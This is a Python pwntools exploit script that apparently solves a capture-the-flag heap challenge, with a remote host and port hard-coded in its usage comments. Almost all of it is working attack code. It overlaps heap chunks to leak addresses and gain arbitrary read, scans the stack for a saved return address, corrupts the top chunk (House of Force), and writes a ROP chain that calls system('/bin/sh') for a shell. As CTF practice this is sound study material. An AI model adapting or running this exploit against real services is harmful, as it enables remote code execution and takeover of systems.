#!/usr/bin/env python3
from pwn import *
import os, sys, glob

context.arch = 'amd64'
context.log_level = os.getenv('LOG', 'info')

BIN = './prob'

def first_existing(paths):
    for x in paths:
        if x and os.path.exists(x):
            return os.path.abspath(x)
    return None

def first_glob(patterns):
    for pat in patterns:
        g = sorted(glob.glob(pat))
        if g:
            return os.path.abspath(g[0])
    return None

# argv:
#   local:  python3 solve_notebook_robust.py ./prob
#   remote: python3 solve_notebook_robust.py chall.blackpinker.com 20492
if len(sys.argv) >= 2 and not (len(sys.argv) == 3 and sys.argv[2].isdigit()):
    BIN = sys.argv[1]
BIN = os.path.abspath(BIN)
BIN_DIR = os.path.dirname(BIN)

LIBC_FILE = first_existing([
    os.getenv('LIBC', ''),
    os.path.join(BIN_DIR, 'libc.so.6'),
    os.path.join(os.getcwd(), 'libc.so.6'),
]) or first_glob([
    os.path.join(BIN_DIR, 'libc.so*'),
    os.path.join(os.getcwd(), 'libc.so*'),
    '/mnt/data/libc.so*',
])

LD_FILE = first_existing([
    os.getenv('LD', ''),
    os.path.join(BIN_DIR, 'ld-linux-x86-64.so.2'),
    os.path.join(os.getcwd(), 'ld-linux-x86-64.so.2'),
]) or first_glob([
    os.path.join(BIN_DIR, 'ld-linux-x86-64.so*'),
    os.path.join(os.getcwd(), 'ld-linux-x86-64.so*'),
    '/mnt/data/ld-linux-x86-64.so*',
])

elf = ELF(BIN, checksec=False) if os.path.exists(BIN) else None

def start():
    if len(sys.argv) == 3 and sys.argv[2].isdigit():
        return remote(sys.argv[1], int(sys.argv[2]))
    if os.getenv('USE_LD') == '1':
        if not LD_FILE or not LIBC_FILE:
            log.failure('USE_LD=1 needs LD=./ld-linux-x86-64.so.2 and LIBC=./libc.so.6')
            raise SystemExit
        return process([LD_FILE, '--library-path', os.path.dirname(LIBC_FILE), BIN])
    return process(BIN)

p = start()
p.recvuntil(b'cmd > ')

def cmd(c):
    p.sendline(str(c).encode() if isinstance(c, int) else c)

def sla(x, y):
    p.sendlineafter(x, str(y).encode() if isinstance(y, int) else y)

def switch(i):
    cmd(0)
    sla(b'Book: ', i)
    p.recvuntil(b'cmd > ')

def write_note(slot, size, data):
    assert len(data) <= size
    cmd(1)
    sla(b'slot: ', slot)
    sla(b'size: ', size)
    # IMPORTANT for remote/socat: this challenge uses a single read(), not a read loop.
    # Keep exploit payloads small (< one TCP segment) whenever possible.
    p.sendafter(b'data: ', data)
    p.recvuntil(b'cmd > ')

def erase(slot):
    cmd(3)
    sla(b'slot: ', slot)
    p.recvuntil(b'cmd > ')

def read_note(slot):
    cmd(2)
    sla(b'slot: ', slot)
    return p.recvuntil(b'\ncmd > ', drop=True)

def tag(slot, val):
    cmd(5)
    sla(b'slot: ', slot)
    sla(b'tag: ', val)
    p.recvuntil(b'cmd > ')

def p64x(x):
    return p64(x & 0xffffffffffffffff)

def u64x(b):
    return u64(b[:8].ljust(8, b'\x00'))

# ----------------------------------------------------------------------
# Stage 1: small overlap.  The old layout used a 0xa10 overwrite, which is
# unreliable over socat because read(0, buf, size) may consume only the first
# TCP segment and leave the rest as menu input.  This layout only needs 0xf0.
#
# book0 | A(0x30) | B(0x50) | C(0x30) | book1(0x310) | d0(0x30) | top
# free A, free B, free C => chunk A + 2*B + C = 0x100 overlaps 0x50 bytes
# into book1, enough to control book1->notes[0].
# ----------------------------------------------------------------------
A1_USZ = 0x20
B1_USZ = 0x40
C1_USZ = 0x20
OVL1_USZ = 0xf0
BOOK1_OFF = 0xb0
BOOK1_HDR = BOOK1_OFF - 0x10
D0_OFF = 0x6e0
CUR_TOP_AFTER_STAGE1_OFF = 0x710

def make_small_overlap():
    switch(0)
    write_note(0, A1_USZ, b'A' * A1_USZ)
    write_note(1, B1_USZ, b'B' * B1_USZ)
    write_note(2, C1_USZ, b'C' * C1_USZ)

    switch(1)
    write_note(0, 0x20, b'D0' * 0x10)  # gives a heap pointer inside victim book1

    switch(0)
    erase(0)
    erase(1)
    erase(2)

    # One-byte partial write preserves old book1 note pointer.
    write_note(0, OVL1_USZ, b'Z')
    leak = read_note(0)
    if len(leak) < BOOK1_OFF + 16:
        log.failure(f'stage1 leak too short: {len(leak)}')
        p.interactive()
        raise SystemExit

    d0_ptr = u64x(leak[BOOK1_OFF + 8: BOOK1_OFF + 16])
    heap_base = d0_ptr - D0_OFF
    curr_top = heap_base + CUR_TOP_AFTER_STAGE1_OFF
    log.success(f'book1 note0 data = {hex(d0_ptr)}')
    log.success(f'Cage heap base   = {hex(heap_base)}')
    log.success(f'Cage current top = {hex(curr_top)}')
    return heap_base, curr_top

heap_base, curr_top = make_small_overlap()


def refill_stage1(book1_payload=b''):
    # Only 0xf0 bytes: reliable on remote.
    buf = bytearray(b'P' * OVL1_USZ)
    # Rebuild victim book1 header.
    buf[BOOK1_HDR:BOOK1_HDR+8] = p64x(0x30)   # previous C chunk size
    buf[BOOK1_HDR+8:BOOK1_HDR+16] = p64x(0x311)
    buf[BOOK1_OFF:BOOK1_OFF+len(book1_payload)] = book1_payload
    switch(0)
    erase(0)
    write_note(0, OVL1_USZ, bytes(buf))


def set_book1_slots(entries):
    # entries are (addr, size), starting at slot 0.
    payload = b''.join(p64x(size) + p64x(addr) for addr, size in entries)
    refill_stage1(payload)


def arb_read(addr, size):
    set_book1_slots([(addr, size)])
    switch(1)
    return read_note(0)

# Sanity check: read the first Note entry of book0 from known Cage heap.
try:
    demo = arb_read(heap_base + 0x10, 0x40)
    log.success('arb_read sanity: ' + demo[:16].hex())
except EOFError:
    log.failure('arb_read sanity caused EOF; remote probably desynced')
    raise

# ----------------------------------------------------------------------
# Stage 2: separate tiny top-chunk corruption.  Put A/B/C/D right before top;
# keep D allocated so C does not merge with top.  The wrong consolidation gives
# an overlapping chunk that reaches D and the real top header at offset 0xd0.
# ----------------------------------------------------------------------
A2_USZ = 0x20
B2_USZ = 0x40
C2_USZ = 0x20
D2_USZ = 0x20
OVL2_USZ = 0xf0
TOP2_HDR_OFF = 0xd0
CUR_TOP_AFTER_STAGE2_OFF = CUR_TOP_AFTER_STAGE1_OFF + 0x30 + 0x50 + 0x30 + 0x30

def corrupt_top_size():
    switch(0)
    # Allocate contiguous chunks after current top.
    write_note(3, A2_USZ, b'a' * A2_USZ)
    write_note(4, B2_USZ, b'b' * B2_USZ)
    write_note(5, C2_USZ, b'c' * C2_USZ)
    write_note(6, D2_USZ, b'd' * D2_USZ)  # guard before top

    erase(3)
    erase(4)
    erase(5)

    buf = bytearray(b'T' * OVL2_USZ)
    # Keep D chunk metadata sane.
    d_hdr = TOP2_HDR_OFF - 0x30
    buf[d_hdr:d_hdr+8] = p64x(0x30)
    buf[d_hdr+8:d_hdr+16] = p64x(0x31)
    # Smash the real top header.
    buf[TOP2_HDR_OFF:TOP2_HDR_OFF+8] = p64x(0x30)
    buf[TOP2_HDR_OFF+8:TOP2_HDR_OFF+16] = p64x(0xffffffffffffffff)
    write_note(3, OVL2_USZ, bytes(buf))
    new_top = heap_base + CUR_TOP_AFTER_STAGE2_OFF
    log.success(f'top size corrupted; real top header = {hex(new_top)}')
    return new_top

# In local mode, finish with the same ret2libc as before, but using robust stages.
def parse_proc_maps(pid):
    out = {}
    try:
        with open(f'/proc/{pid}/maps', 'r', encoding='utf-8', errors='replace') as f:
            for line in f:
                parts = line.rstrip('\n').split(maxsplit=5)
                if len(parts) < 6:
                    continue
                rng, perms, off_s, dev, inode, path = parts
                if not path.startswith('/'):
                    continue
                start = int(rng.split('-')[0], 16)
                off = int(off_s, 16)
                base = start - off
                if path not in out or base < out[path]:
                    out[path] = base
    except Exception:
        pass
    return out

def resolve_local_libc():
    if len(sys.argv) == 3 and sys.argv[2].isdigit():
        return None, None
    maps = parse_proc_maps(p.pid)
    libc_base = None
    pie_base = None
    mapped_libc = None
    for path, base in maps.items():
        if 'libc.so' in os.path.basename(path):
            libc_base = base
            mapped_libc = path
        if os.path.abspath(path) == BIN or os.path.basename(path) == os.path.basename(BIN):
            pie_base = base
    return (libc_base, mapped_libc), pie_base

# Remote mode: stop after robust primitives unless the user gives bases.
remote_mode = (len(sys.argv) == 3 and sys.argv[2].isdigit())
if remote_mode and not os.getenv('LIBC_BASE'):
    log.info('Remote robust stage is OK. No /proc maps remotely, so libc/stack leak is still needed.')
    log.info('Try this first: LOG=debug python3 solve_notebook_robust.py chall.blackpinker.com 20492')
    p.interactive()
    raise SystemExit

libc_base = None
mapped_libc = None
pie_base = None
if remote_mode:
    libc_base = int(os.getenv('LIBC_BASE'), 16)
else:
    (libc_base, mapped_libc), pie_base = resolve_local_libc()

if not LIBC_FILE and mapped_libc:
    LIBC_FILE = mapped_libc
if not LIBC_FILE or not libc_base:
    log.failure('Need libc file and libc base for final ROP')
    p.interactive()
    raise SystemExit

libc = ELF(LIBC_FILE, checksec=False)
libc.address = libc_base
log.success(f'libc @ {hex(libc.address)}')
if pie_base:
    log.info(f'PIE  @ {hex(pie_base)}')

rop = ROP(libc)
ret = rop.find_gadget(['ret'])[0]
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']
log.info(f'pop rdi={hex(pop_rdi)} ret={hex(ret)} system={hex(system)} binsh={hex(binsh)}')

# Leak environ and scan stack.
environ_addr = libc.sym.get('environ', None) or libc.sym['__environ']
envp = u64x(arb_read(environ_addr, 8))
log.success(f'environ = {hex(envp)}')

main_ret_values = []
if '__libc_init_first' in libc.sym:
    main_ret_values.append(libc.sym['__libc_init_first'] + 0x8a)
if '__libc_start_main' in libc.sym:
    for off in (0x80, 0x85, 0x8a, 0xf3, 0x13a):
        main_ret_values.append(libc.sym['__libc_start_main'] + off)
main_ret_values = list(dict.fromkeys(main_ret_values))

saved_rip = None
for span in (0x20000, 0x80000, 0x200000, 0x800000):
    lo = envp - span
    hi = envp + 0x1000
    log.info(f'scanning stack [{hex(lo)}, {hex(hi)})')
    for page in range(lo & ~0xfff, hi, 0x1000):
        data = arb_read(page, 0x1000)
        if len(data) < 8:
            continue
        for off in range(0, len(data) - 7, 8):
            if u64x(data[off:off+8]) in main_ret_values:
                saved_rip = page + off
                break
        if saved_rip:
            break
    if saved_rip:
        break

if not saved_rip:
    log.failure('Could not find main saved RIP')
    p.interactive()
    raise SystemExit
log.success(f'main saved RIP slot = {hex(saved_rip)}')

new_top = corrupt_top_size()

target_payload = saved_rip - 8
new_top_header = target_payload - 0x10
delta = (new_top_header - new_top) & 0xffffffffffffffff
filler_user_size = delta - 0x10
log.success(f'House-of-Force target payload = {hex(target_payload)}')
log.info(f'filler user size = {hex(filler_user_size)}')

switch(0)
# Short write; size is huge, but read() returns after one byte.
write_note(7, filler_user_size, b'F')

payload = flat(
    0xdeadbeefdeadbeef,
    ret,
    pop_rdi,
    binsh,
    system,
)
write_note(8, len(payload), payload)
log.success('ROP written; exiting main')
cmd(6)
p.interactive()
